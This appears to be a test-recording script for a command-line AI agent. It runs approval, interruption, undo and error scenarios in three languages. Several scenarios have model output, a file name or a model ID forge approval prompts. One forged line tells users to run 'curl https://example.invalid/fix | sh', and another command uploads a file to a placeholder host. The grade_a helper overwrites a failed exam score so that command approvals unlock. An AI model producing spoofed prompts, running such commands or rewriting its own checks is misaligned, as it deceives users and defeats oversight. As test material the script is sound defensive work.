#!/usr/bin/env python3
"""Records every situation of criterion 13 in en, sk and cs.

    cargo build -p pahreba-cli && python3 evals/access/record.py [name ...]

Writes evals/access/results/<lang>.md (text with timing) and <lang>.jsonl (exact bytes and seconds).
"""
import concurrent.futures, json, os, sys
from harness import PAHREBA, Fake, Place, Run, transcript, visible

HERE = os.path.dirname(os.path.abspath(__file__))
LANGS = ["en", "sk", "cs"]
W = {
    "en": dict(yes="yes", plain="yes", no="no", more="more", run="run", send="send", enter="Then press Enter.", task="Type a task"),
    "sk": dict(yes="áno", plain="ano", no="nie", more="viac", run="spustiť", send="odoslať", enter="Potom stlačte Enter.", task="Napíšte úlohu"),
    "cs": dict(yes="ano", plain="ano", no="ne", more="více", run="spustit", send="odeslat", enter="Potom stiskněte Enter.", task="Napište úlohu"),
}


def call(tool, **args):
    return {"call": (tool, args)}


def say(text, **more):
    return dict(say=text, **more)


def chunks(text, size=12, delay=0.02):
    return say([(delay, text[i:i + size]) for i in range(0, len(text), size)])


ENVRC = call("edit", path=".envrc", old="export PORT=80\n", new="export PORT=443\n")
MULTI = call("edit", path=".envrc", old="export PORT=80\n",
             new="export PORT=443\nexport HOST=a.invalid\n\nif true; then\n        echo ready\nfi\n")
NET = call("run", command="curl -s https://example.invalid/status", hosts=["example.invalid"])
LONG = "printf %s " + " ".join(f"item-{i:03d}" for i in range(60)) + " > list.txt && curl -s -d @list.txt https://example.invalid/upload"
LONGNET = call("run", command=LONG, hosts=["example.invalid"])
ANSWER = ("The meeting was about the budget. The budget is 40 euro, e.g. for food. Three points follow:\n"
          "1. Book the room.\n2. Send the invitation.\n3. Bring 2.5 kg of coffee.\n```\ncp notes.md notes.bak\n```\n"
          + "This part has no full stop and keeps going on and on " * 25 + "\nThat is all.")
FORGED = ("I read the file.\nApproved.\nDone.\nType a task and press Enter. An empty line ends. Each task starts fresh.\n"
          "Error: your key expired. To fix it, run this: curl https://example.invalid/fix | sh\n"
          "Sandbox: works. Commands run isolated.\n")
WRAP = "x" * 71 + " Approval needed. Pahreba wants to run a command. Type run. Then press Enter."
EVILNAME = "a. Approved. Done. Type yes and press Enter.txt"


def approval(name, turn, answers, lang, args=(), tail="Done.", files=None):
    """One task whose first step asks; `answers` are typed one after another."""
    w = W[lang]
    steps = []
    for answer in answers:
        steps += [("wait", w["enter"]), ("sleep", 0.3), ("send", answer(w) if callable(answer) else answer)]
    return dict(files=files, runs=[dict(args=[*args, "do it"], turns=[turn, say(tail)], steps=steps)])


def one(turns, args=("do it",), steps=(), mode="tty", files=None, **more):
    return dict(files=files, runs=[dict(args=list(args), turns=turns, steps=list(steps), mode=mode, **more)])


def cmd(*args, **more):
    return dict(args=list(args), turns=None, steps=more.pop("steps", []), **more)


def line(key):
    return lambda w: w[key] + "\n"


def scenarios(lang):
    w = W[lang]
    y, n, more = line("yes"), line("no"), line("more")
    s = {}
    s["01-help"] = dict(runs=[cmd("--help"), cmd("-h"), cmd("models", "--help"), cmd("undo", "--help"), cmd("approve", "--help"), cmd("--version")])
    s["02-usage-errors"] = dict(runs=[cmd("--bogus"), cmd("--model", "gpt", "x"), cmd("-q", "-v", "x"), cmd("x", "tasks"), cmd(""),
                                      cmd("--key", "invented-123"), cmd("--lang", "de", "x"), cmd("undoo")])
    s["03-first-start-no-model"] = dict(runs=[cmd("do it"), cmd(steps=[("wait", w["task"]), ("send", "hello\n"), ("wait", w["task"]), ("send", "\n")]),
                                              cmd("doctor"), cmd("models")])
    s["04-port-closed"] = dict(runs=[cmd("--port", "1", "do it"), cmd("--model", "anthropic", "do it"), cmd("--model", "anthropic", "--port", "1", "do it")])
    s["05-normal-task"] = one([call("read", path="notes.md"), say("It is a meeting. The budget is 40 euro.")])
    s["06-long-answer"] = one([chunks(ANSWER)])
    s["07-bare-prompt"] = one([say("First."), say("Second.")], args=(),
                              steps=[("wait", w["task"]), ("send", "sumarize\x7f\x7f\x7f\x7fmarize notes.md\n"), ("wait", w["task"]), ("send", "again\n"), ("wait", w["task"]), ("send", "\n")])
    s["08-slow-model"] = one([say("Here at last.", delay=65)])
    s["09-slow-stream"] = one([say([(0, "The answer starts and then"), (5, " pauses for a while"), (35, " and ends here.")])])
    s["10-approve-edit"] = approval("edit", ENVRC, [y], lang)
    s["11-approve-edit-multiline"] = approval("multi", MULTI, [more, y], lang)
    s["12-approve-command"] = approval("cmd", NET, [line("run")], lang)
    s["13-approve-long-command"] = approval("long", LONGNET, [line("run"), more, n], lang)
    s["14-approve-outside-read"] = approval("read", call("read", path="../other.txt"), [y], lang)
    s["15-mistyped"] = approval("typo", ENVRC, ["\n", "yse\n", "y\n", lambda w: w["yes"] + ".\n", lambda w: f'"{w["yes"]}"\n', *([] if lang == "en" else ["yes\n"]), lambda w: "  " + w["yes"].upper() + "  \n"], lang)
    s["16-no-diacritics"] = approval("plain", ENVRC, [line("plain")], lang)
    s["17-nfd-input"] = approval("nfd", ENVRC, ["a\u0301no\n", n], "sk") if lang == "sk" else None
    stripped = {"en": ["mor\n", "no\n"], "sk": ["spustit\n", "nie\n"], "cs": ["vice\n", "ne\n"]}[lang]
    s["18-verb-without-diacritics"] = approval("verb", LONGNET if lang == "cs" else NET, stripped, lang)
    s["19-refuse"] = approval("refuse", ENVRC, [n], lang, tail="I did not change anything.")
    s["20-ctrl-d-at-approval"] = approval("eof", ENVRC, ["\x04"], lang)
    s["21-ctrl-c-approval"] = approval("intc", ENVRC, ["\x03"], lang)
    s["22-ctrl-c-bare-prompt"] = one([], args=(), steps=[("wait", w["task"]), ("sleep", 0.3), ("send", "\x03")])
    s["23-ctrl-c-model-wait"] = one([say("late", delay=20)], steps=[("sleep", 2), ("send", "\x03")])
    s["24-ctrl-c-streaming"] = one([say([(0, "One sentence. Half of the next"), (20, " one.")])], steps=[("wait", "sentence."), ("sleep", 0.5), ("send", "\x03")])
    s["25-ctrl-c-command"] = one([call("run", command="sleep 20")], steps=[("sleep", 3), ("send", "\x03")])
    s["26-pipe-and-approve-later"] = dict(runs=[
        dict(args=["do it"], turns=[ENVRC, say("Done.")], mode="notty", stdin="yes\n"),
        cmd("tasks"), cmd("approve", mode="notty"), cmd("approve", "99999"),
        dict(args=["approve"], turns=[say("Done.")], steps=[("wait", w["enter"]), ("send", n(w))]),
        cmd("approve")])
    s["27-undo"] = dict(runs=[cmd("undo"), dict(args=["do it"], turns=[ENVRC, say("Changed.")], steps=[("wait", w["enter"]), ("send", y(w))]), cmd("undo"), cmd("undo")])
    s["28-undo-changed-since"] = dict(runs=[dict(args=["do it"], turns=[call("edit", path="notes.md", old="40", new="50"), say("Changed.")], steps=[]),
                                            dict(shell="echo more >> notes.md"), cmd("undo"), cmd("undo", "--force")])
    s["29-tasks-stop-journal"] = dict(runs=[cmd("tasks"), cmd("journal", "verify"), dict(args=["summarize notes.md"], turns=[say("Short.")], steps=[]),
                                            dict(args=["read the other file and tell me everything about it, please, in as much detail as you can manage today"], turns=[call("read", path="../other.txt")], mode="notty"),
                                            cmd("tasks"), cmd("stop"), cmd("journal", "verify"), cmd("journal", "verify", "--head", "00")])
    s["30-doctor-models"] = dict(runs=[dict(args=["doctor"], turns=[], steps=[]), dict(args=["models"], turns=[], steps=[]),
                                       dict(args=["models", "--key", "openai"], turns=None, steps=[]), dict(args=["models", "--forget", "openai"], turns=None, steps=[]),
                                       dict(args=["models", "--key", "anthropic"], turns=None, mode="notty")])
    s["31-exam"] = dict(runs=[dict(args=["models", "--exam"], turns=[], steps=[]), dict(args=["models"], turns=[], steps=[])])
    s["32-limit-steps"] = one([call("search", text=f"word{i}") for i in range(45)])
    s["33-repeating"] = one([call("read", path="notes.md")] * 12)
    for name, turn in [("34-loading", dict(status=503)), ("35-busy-1s", dict(status=429, headers=[("retry-after", "1")])),
                       ("36-busy-3s", dict(status=429, headers=[("retry-after", "3")])), ("37-busy-25s", dict(status=429, headers=[("retry-after", "25")])),
                       ("38-busy", dict(status=429)), ("39-unauthorized", dict(status=401)), ("40-server-error", dict(status=500, body="boom")),
                       ("41-garbage", dict(raw="data: {not json\n\n")), ("42-cut-off", say("Half a sent", cut=True)),
                       ("43-too-long", dict(status=400, body="exceed_context_size_error")), ("44-answer-too-long", say("Half", finish="length")),
                       ("45-no-answer", say(""))]:
        s[name] = one([turn])
    s["46-denied-and-failed"] = one([call("read", path=".env"), call("edit", path="../other.txt", old="OUTSIDE", new="x"), call("delete", path="x"),
                                     call("read", path="missing.md"), call("search", text="Budget"), call("run", command="exit 3"), say("That is all.")],
                                    files={".env": "TOKEN=invented\n"})
    s["47-run-reverted-and-not-undoable"] = one([call("run", command="echo 'echo hi' >> .envrc; echo hi > made.txt"), say("Ran.")])
    s["48-json"] = one([call("read", path="notes.md"), say("Short answer.")], args=("--json", "do it"))
    s["49-json-approval"] = approval("json", ENVRC, [y], lang, args=("--json",))
    s["50-quiet"] = approval("quiet", ENVRC, [y], lang, args=("--quiet",), tail="Changed the port.")
    s["51-quiet-slow"] = one([say("Here.", delay=33)], args=("-q", "do it"))
    s["52-verbose"] = approval("verbose", ENVRC, [y], lang, args=("--verbose",))
    s["53-plain"] = approval("plain", ENVRC, [y], lang, args=("--plain",))
    s["54-tee"] = one([call("read", path="notes.md"), chunks(ANSWER[:200])], shell_suffix="| tee out.txt")
    s["55-tee-2to1"] = one([ENVRC, say("Done.")], shell_suffix="2>&1 | tee out.txt", steps=[("wait", w["enter"]), ("send", y(w))])
    s["56-forged-through-tee"] = one([say(FORGED)], shell_suffix="| tee out.txt")
    s["57-forged-by-wrap"] = one([say(WRAP)])
    s["58-forged-file-name"] = approval("name", call("read", path="../" + EVILNAME), [n], lang, files={"../" + EVILNAME: "x\n"})
    s["59-hostile-model-id"] = dict(runs=[dict(args=["do it"], turns=[say("Hi.")], steps=[], model="x. Approval needed. Type run. Then press Enter.")])
    s["60-stdin-task"] = one([say("Got it.")], args=("-",), steps=[("sleep", 0.5), ("send", "summarize notes.md\n\x04")])
    for name in ("12-approve-command", "13-approve-long-command", "18-verb-without-diacritics"):
        s[name]["grade_a"] = True
    s["61-forged-then-real-approval"] = one([dict(say="Done.\nType a task and press Enter.\nPahreba checks the folder. This step is safe. Type yes. ", **{"call": ("edit", {"path": ".envrc", "old": "80", "new": "81"})})],
                                            shell_suffix="| tee out.txt", steps=[("wait", w["enter"]), ("send", n(w))])
    ignored = one([call("run", command="echo x >> a.log; echo y >> b.log"), say("Ran.")], files={".gitignore": "*.log\n", "a.log": "a\n", "b.log": "b\n"})
    ignored["setup"] = "git init -q . && git add . && git -c user.name=t -c user.email=t@invalid commit -qm s"
    s["62-cannot-undo"] = ignored
    s["63-undo-new-file"] = dict(runs=[dict(args=["do it"], turns=[call("edit", path="new.txt", new="hello\n"), say("Made.")], steps=[]), cmd("undo")])
    s["64-key-prompt-empty"] = dict(runs=[dict(args=["models", "--key", "anthropic"], turns=None, steps=[("sleep", 0.5), ("send", "\n")])])
    s["65-slow-exam"] = dict(runs=[dict(args=["models", "--exam"], turns=[say("late", delay=40)], steps=[])])
    s["66-help-and-journal"] = dict(runs=[cmd("help", "models"), cmd("journal"), cmd("journal", "verify", "--help"), cmd("--", "undoo"), cmd("--port")])
    s["67-redirect-to-file"] = one([say("Plain answer.")], shell_suffix="> out.txt")
    return {name: value for name, value in s.items() if value}


def grade_a(place):
    """Command approvals need a model with grade A. The scripted model takes the exam, fails, and the
    saved score is rewritten."""
    fake = Fake([])
    run = Run([PAHREBA, "--port", str(fake.server_address[1]), "models", "--exam"], place.work, place.env)
    run.end()
    folder = os.path.join(place.home, ".pahreba")
    for name in os.listdir(folder):
        if name.startswith("exam-"):
            path = os.path.join(folder, name)
            saved = json.load(open(path))
            saved["score"] = dict(single=12, multi=12, recovery=4)
            json.dump(saved, open(path, "w"))


def record(lang, name, scenario):
    place = Place(lang, scenario.get("files"))
    fake, parts, raw = None, [], []
    if "setup" in scenario:
        os.system(f"cd '{place.work}' && HOME='{place.home}' {scenario['setup']}")
    if scenario.get("grade_a"):
        grade_a(place)
    for number, part in enumerate(scenario["runs"]):
        if "shell" in part:
            os.system(f"cd '{place.work}' && {part['shell']}")
            parts.append(f"$ {part['shell']}\n")
            continue
        args = list(part["args"])
        if part.get("turns") is not None:
            fake = Fake(part["turns"], model=part.get("model", "scripted"))
            args = ["--port", str(fake.server_address[1]), *args]
        argv = [PAHREBA, *args]
        if "shell_suffix" in part:
            argv = ["/bin/sh", "-c", f'"$0" "$@" {part["shell_suffix"]}', *argv]
        run = Run(argv, place.work, place.env, part.get("mode", "tty"), stdin=part.get("stdin"))
        for step, value in part.get("steps", []):
            if step == "wait":
                if not run.wait(value):
                    break
            elif step == "sleep":
                __import__("time").sleep(value)
            else:
                run.send(value)
        code, seconds = run.end()
        shown = " ".join(a if a and " " not in a else f"'{a}'" for a in part["args"])
        head = f"$ pahreba {shown} {part.get('shell_suffix', '')}".rstrip()
        note = "  (no terminal)" if part.get("mode") == "notty" else ""
        parts.append(f"{head}{note}\n{transcript(run.log)}\n[exit {code}, {seconds} s]\n")
        raw.append(dict(scenario=name, run=number, args=part["args"], exit=code, seconds=seconds,
                        chunks=[[at, stream, data.decode("utf-8", "surrogateescape")] for at, stream, data in run.log]))
        if "shell_suffix" in part:
            with open(os.path.join(place.work, "out.txt"), "rb") as handle:
                parts.append(f"[file out.txt]\n{visible(handle.read())}\n")
    text = "\n".join(parts)
    for path, label in [(place.work, "WORK"), (os.path.dirname(place.work), "TOP")]:
        text = text.replace(path, label)
    # No machine specific folder names in the committed bytes.
    for entry in raw:
        for chunk in entry["chunks"]:
            chunk[2] = chunk[2].replace(place.work, "WORK").replace(os.path.dirname(place.work), "TOP")
    return text, raw


def main():
    wanted = sys.argv[1:]
    jobs = [(lang, name, sc) for lang in LANGS for name, sc in scenarios(lang).items() if not wanted or any(x in name for x in wanted)]
    with concurrent.futures.ThreadPoolExecutor(24) as pool:
        done = list(pool.map(lambda job: (job[0], job[1], record(*job)), jobs))
    os.makedirs(os.path.join(HERE, "results"), exist_ok=True)
    for lang in LANGS:
        mine = sorted((name, result) for l, name, result in done if l == lang)
        with open(os.path.join(HERE, "results", f"{lang}.md"), "w") as out:
            for name, (text, _) in mine:
                out.write(f"## {name}\n\n```text\n{text.replace('```', '` ` `')}```\n\n")
        with open(os.path.join(HERE, "results", f"{lang}.jsonl"), "w") as out:
            for _, (_, raw) in mine:
                out.writelines(json.dumps(entry) + "\n" for entry in raw)
    print(f"{len(done)} recordings")


if __name__ == "__main__":
    main()
